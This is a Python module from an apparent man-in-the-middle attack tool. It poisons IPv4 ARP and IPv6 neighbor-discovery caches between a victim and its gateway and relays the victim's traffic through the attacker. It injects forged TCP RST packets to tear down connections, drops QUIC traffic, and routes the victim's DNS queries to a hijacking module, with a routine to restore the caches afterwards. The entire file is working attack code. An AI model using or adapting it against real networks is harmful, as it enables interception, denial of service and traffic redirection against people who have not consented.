"""The MITM core: ARP/ND poisoning, forwarding, RST flooding, cleanup."""

import threading
import time

from scapy.all import (
    ARP, DNS, Ether, IP, IPv6, TCP, UDP, sendp, sniff
)
from scapy.layers.inet6 import ICMPv6ND_NA, ICMPv6NDOptDstLLAddr

import dns_hijack
from config import MODE_BOTH, MODE_RST, SPOOF_INTERVAL_V4, SPOOF_INTERVAL_V6
from state import state


# ------------------------------------------------------------ poison loops

def arp_spoof_loop():
    """IPv4: tell target and gateway that WE are the other one."""
    while state.running:
        try:
            sendp(Ether(dst=state.target_mac) /
                  ARP(op=2, pdst=state.target_ip, hwdst=state.target_mac,
                      psrc=state.gw_ip),
                  verbose=0)
            sendp(Ether(dst=state.gw_mac) /
                  ARP(op=2, pdst=state.gw_ip, hwdst=state.gw_mac,
                      psrc=state.target_ip),
                  verbose=0)
        except Exception as e:
            print(f"[!] ARP spoof error: {e}")
        time.sleep(SPOOF_INTERVAL_V4)


def nd_spoof_loop():
    """IPv6: poison neighbor discovery between victim and gateway."""
    from discovery import get_v6_for_mac
    while state.running:
        try:
            if not state.gw_v6:
                time.sleep(SPOOF_INTERVAL_V6)
                continue
            state.v6_addrs = get_v6_for_mac(state.target_mac)

            for v6 in list(state.v6_addrs):
                sendp(Ether(dst=state.target_mac) /
                      IPv6(src=state.gw_v6, dst=v6) /
                      ICMPv6ND_NA(tgt=state.gw_v6, R=1, S=1, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=state.my_mac),
                      verbose=0)
                sendp(Ether(dst=state.gw_mac) /
                      IPv6(src=v6, dst=state.gw_v6) /
                      ICMPv6ND_NA(tgt=v6, R=0, S=1, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=state.my_mac),
                      verbose=0)
        except Exception as e:
            print(f"[!] ND spoof error: {e}")
        time.sleep(SPOOF_INTERVAL_V6)


# ------------------------------------------------------------ packet tools

def send_rst4(src_ip, dst_ip, sport, dport, seq):
    """IPv4 forged RST with explicit next-hop MAC."""
    dmac = state.target_mac if dst_ip == state.target_ip else state.gw_mac
    sendp(Ether(dst=dmac) /
          IP(src=src_ip, dst=dst_ip) /
          TCP(sport=sport, dport=dport, flags="R", seq=seq, window=0),
          verbose=0)


def send_rst6(src_ip, dst_ip, sport, dport, seq):
    """IPv6 forged RST with explicit next-hop MAC."""
    dmac = state.target_mac if dst_ip in state.v6_addrs else state.gw_mac
    sendp(Ether(dst=dmac) /
          IPv6(src=src_ip, dst=dst_ip) /
          TCP(sport=sport, dport=dport, flags="R", seq=seq, window=0),
          verbose=0)


def forward(pkt):
    """Forward a captured packet through the MITM with correct next-hop MAC."""
    eth = pkt[Ether].copy()
    if (IP in pkt and pkt[IP].src == state.target_ip) or \
       (IPv6 in pkt and pkt[IPv6].src in state.v6_addrs):
        eth.dst = state.gw_mac        # victim -> internet
    else:
        eth.dst = state.target_mac    # internet -> victim
    sendp(eth, verbose=0)


def is_quic(pkt):
    """QUIC / HTTP-3 runs on UDP 443 in both directions."""
    return (UDP in pkt and
            (pkt[UDP].sport == 443 or pkt[UDP].dport == 443))


# ------------------------------------------------------------ main handler

def reset_handler(pkt):
    """The MITM: forward, kill TCP, hijack DNS per attack mode."""
    if Ether not in pkt:
        return
    # Only process packets addressed to US (the MITM). This also stops us
    # from re-sniffing (and re-forwarding) our own transmissions.
    if state.my_mac and pkt[Ether].dst.lower() != state.my_mac:
        return

    do_rst = state.attack_mode in (MODE_RST, MODE_BOTH)
    do_take = state.attack_mode in ("takeover", MODE_BOTH)

    # ---- IPv6 path ----
    if IPv6 in pkt:
        v6 = pkt[IPv6]
        if v6.src not in state.v6_addrs and v6.dst not in state.v6_addrs:
            return
        if (do_take and UDP in pkt and pkt[UDP].dport == 53
                and DNS in pkt and v6.src in state.v6_addrs):
            dns_hijack.answer_dns6(pkt)
            return
        if do_rst and is_quic(pkt):
            return                          # blackhole QUIC
        if TCP not in pkt:
            forward(pkt)                   # pass ICMPv6/others
            return
        tcp = pkt[TCP]
        if do_rst and (tcp.flags.R or not tcp.flags.A):
            return
        forward(pkt)
        if do_rst:
            send_rst6(v6.src, v6.dst, tcp.sport, tcp.dport, tcp.seq)
            send_rst6(v6.dst, v6.src, tcp.dport, tcp.sport, tcp.ack)
            key = ("v6", v6.src, tcp.sport, v6.dst, tcp.dport)
            if key not in state.killed_conns:
                state.killed_conns.add(key)
                print(f"[x] RST6 {v6.src}:{tcp.sport} -> "
                      f"{v6.dst}:{tcp.dport}")
        return

    # ---- IPv4 path ----
    if IP not in pkt:
        return
    ip = pkt[IP]
    if ip.src != state.target_ip and ip.dst != state.target_ip:
        return
    # DNS hijack: any UDP/53 query from the victim, whatever resolver
    if (do_take and UDP in pkt and pkt[UDP].dport == 53
            and DNS in pkt and ip.src == state.target_ip):
        dns_hijack.answer_dns4(pkt)
        return
    # Traffic addressed TO us: let the kernel handle it — the HTTP server
    # answers port 80, closed ports get a TCP RST from the OS (fast fail).
    if do_take and ip.dst == state.my_ip:
        return
    if do_rst and is_quic(pkt):
        return
    if TCP not in pkt:
        forward(pkt)                       # pass DNS/ICMP/etc.
        return
    tcp = pkt[TCP]
    if do_rst and (tcp.flags.R or not tcp.flags.A):
        return

    forward(pkt)
    if do_rst:
        send_rst4(ip.src, ip.dst, tcp.sport, tcp.dport, tcp.seq)
        send_rst4(ip.dst, ip.src, tcp.dport, tcp.sport, tcp.ack)
        key = ("v4", ip.src, tcp.sport, ip.dst, tcp.dport)
        if key not in state.killed_conns:
            state.killed_conns.add(key)
            print(f"[x] RST {ip.src}:{tcp.sport} -> {ip.dst}:{tcp.dport}")


# ------------------------------------------------------------ cleanup

def restore_arp():
    """Re-associate target and gateway with each other's real MACs."""
    print("\n[*] Restoring network...")
    try:
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
              ARP(op=2, pdst=state.target_ip, psrc=state.gw_ip,
                  hwsrc=state.gw_mac),
              count=5, verbose=0)
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
              ARP(op=2, pdst=state.gw_ip, psrc=state.target_ip,
                  hwsrc=state.target_mac),
              count=5, verbose=0)
        if state.gw_v6:
            for v6 in list(state.v6_addrs):
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
                      IPv6(src=state.gw_v6, dst=v6) /
                      ICMPv6ND_NA(tgt=state.gw_v6, R=1, S=0, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=state.gw_mac),
                      count=5, verbose=0)
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") /
                      IPv6(src=v6, dst=state.gw_v6) /
                      ICMPv6ND_NA(tgt=v6, R=0, S=0, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=state.target_mac),
                      count=5, verbose=0)
    except Exception:
        pass


def start_spoofers():
    """Spawn the poison threads appropriate for the network."""
    threads = [threading.Thread(target=arp_spoof_loop, daemon=True)]
    if state.gw_v6:
        threads.append(threading.Thread(target=nd_spoof_loop, daemon=True))
    for t in threads:
        t.start()
    return threads
